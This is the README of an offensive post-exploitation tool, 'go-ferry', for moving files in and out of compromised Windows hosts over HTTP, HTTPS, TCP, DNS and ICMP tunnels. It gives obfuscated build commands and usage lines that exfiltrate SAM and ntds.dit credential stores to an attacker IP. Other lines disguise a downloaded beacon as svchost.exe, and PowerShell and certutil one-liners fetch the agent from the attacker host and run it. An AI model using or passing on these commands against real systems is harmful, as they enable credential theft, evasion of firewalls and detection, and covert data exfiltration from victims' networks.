# go-ferry

Bidirectional file transfer tool for compromised Windows hosts. A lightweight server runs on Kali; a single self-contained agent binary runs on the target with **no admin privileges required**.

## Architecture

```
Kali (ferry-srv)  ←──────────────────────────────→  Windows (ferry-agent.exe)
                      HTTP  · HTTPS · TCP · DNS · ICMP
```

All five transports are active simultaneously on the server. The agent picks one via `--proto` or auto-probes them in order.

## Protocols

| Flag | Transport | Default Port | Notes |
|------|-----------|-------------|-------|
| `--http` | HTTP | 8080 | Plain REST (PUT/GET) |
| `--https` | HTTPS | 8443 | TLS, self-signed cert auto-generated |
| `--tcp` | Raw TCP | 9090 | Binary framed, chunked |
| `--dns` | DNS TXT tunnel | 5353 | Direct UDP to server IP, bypasses resolver |
| `--icmp` | ICMP echo | — | `IcmpSendEcho` API, no admin on Windows |

## Build

**Server (Kali):**
```bash
go build -o ferry-srv ./cmd/srv/
```

**Agent — standard:**
```bash
GOOS=windows GOARCH=amd64 go build -o ferry-agent.exe ./cmd/agent/
```

**Agent — obfuscated (recommended for engagements):**
```bash
go install mvdan.cc/garble@latest   # one-time
GOOS=windows GOARCH=amd64 garble -seed=random -literals -tiny build -trimpath -o ferry-agent.exe ./cmd/agent/
```

## Usage

### Server (Kali)

```bash
# Start all listeners with defaults
./ferry-srv

# Custom staging directory and specific ports
./ferry-srv --dir /tmp/loot --http 80 --https 443 --tcp 4444 --dns 53 --icmp

# Disable unwanted protocols
./ferry-srv --https 0 --dns 0 --icmp=false

# Provide your own TLS cert
./ferry-srv --cert server.crt --key server.key
```

Server flags:

| Flag | Default | Description |
|------|---------|-------------|
| `--dir` | `./stage` | Directory to store received files |
| `--lhost` | `0.0.0.0` | Bind address |
| `--http` | `8080` | HTTP port (0 = disable) |
| `--https` | `8443` | HTTPS port (0 = disable) |
| `--tcp` | `9090` | TCP port (0 = disable) |
| `--dns` | `5353` | DNS port (0 = disable) |
| `--icmp` | off | Enable ICMP listener (requires root or `cap_net_raw`) |
| `--cert` | auto | TLS certificate PEM file |
| `--key` | auto | TLS private key PEM file |

Give ICMP socket permission without running as root:
```bash
sudo setcap cap_net_raw+ep ./ferry-srv
```

### Agent (Windows target)

```
ferry-agent.exe --server <kali_ip> [--proto <proto>] [--port <port>] <command> [args]
```

**Commands:**

```cmd
# Upload a file
ferry-agent.exe --server 10.10.10.5 put C:\Users\user\secrets.txt
ferry-agent.exe --server 10.10.10.5 put C:\SAM sam_backup

# Download a file
ferry-agent.exe --server 10.10.10.5 get beacon.exe
ferry-agent.exe --server 10.10.10.5 get beacon.exe C:\Windows\Temp\svchost.exe

# List staged files
ferry-agent.exe --server 10.10.10.5 ls
```

**Select protocol:**
```cmd
ferry-agent.exe --server 10.10.10.5 --proto http  put loot.zip
ferry-agent.exe --server 10.10.10.5 --proto https put loot.zip
ferry-agent.exe --server 10.10.10.5 --proto tcp   put loot.zip
ferry-agent.exe --server 10.10.10.5 --proto dns   put loot.zip
ferry-agent.exe --server 10.10.10.5 --proto icmp  put loot.zip
ferry-agent.exe --server 10.10.10.5 --proto auto  put loot.zip  # probe all (default)
```

**Override port:**
```cmd
ferry-agent.exe --server 10.10.10.5 --proto http --port 80 put file.txt
```

### Windows one-liners (drop agent without touching disk)

```powershell
# Download and run in memory via PowerShell
$b = (New-Object Net.WebClient).DownloadData('http://10.10.10.5:8080/files/ferry-agent.exe')
[System.IO.File]::WriteAllBytes("$env:TEMP\svc.exe", $b)
& "$env:TEMP\svc.exe" --server 10.10.10.5 put C:\Windows\NTDS\ntds.dit
```

```cmd
# certutil download (if HTTP is available)
certutil -urlcache -split -f http://10.10.10.5:8080/files/ferry-agent.exe %TEMP%\svc.exe
%TEMP%\svc.exe --server 10.10.10.5 ls
```

## Protocol Notes

### DNS Tunneling
The agent sends TXT queries **directly to the server IP** on the DNS port — no domain delegation required. Data is hex-encoded and split across DNS label fields (max 63 chars each). Throughput is low (~90 bytes/round-trip) but it passes through most strict firewalls that allow outbound DNS.

```
Query:  <hex_data_0>.<hex_data_1>.<op>.<session>.ferry  →  server:5353/udp
Reply:  TXT record with hex-encoded response
```

### ICMP Tunneling
Uses the Windows `IcmpSendEcho` API from `iphlpapi.dll` — **no elevated privileges** needed on the agent side. The server needs `cap_net_raw` or root to open a raw IP socket. Data is framed inside ICMP echo request/reply payloads (~1400 bytes per packet).

### HTTPS
The server auto-generates a self-signed ECDSA P-256 certificate at startup if `--cert`/`--key` are not provided. The agent skips certificate verification (`InsecureSkipVerify`).

## File Structure

```
go-ferry/
├── cmd/
│   ├── srv/main.go          # Server binary entry point
│   └── agent/main.go        # Agent binary entry point
├── internal/
│   ├── proto/proto.go        # Binary frame format (TCP transport)
│   ├── client/
│   │   ├── mover.go          # Mover interface
│   │   ├── http.go           # HTTP + HTTPS client
│   │   ├── tcp.go            # TCP client
│   │   ├── dns.go            # DNS tunneling client
│   │   ├── icmp_windows.go   # ICMP client (IcmpSendEcho, Windows)
│   │   └── icmp_unix.go      # ICMP client (raw socket, Linux/testing)
│   └── server/
│       ├── server.go         # Stage directory + HTTP/HTTPS server
│       ├── tcp.go            # TCP server
│       ├── dns.go            # DNS server
│       └── icmp.go           # ICMP server (raw socket)
└── go.mod
```
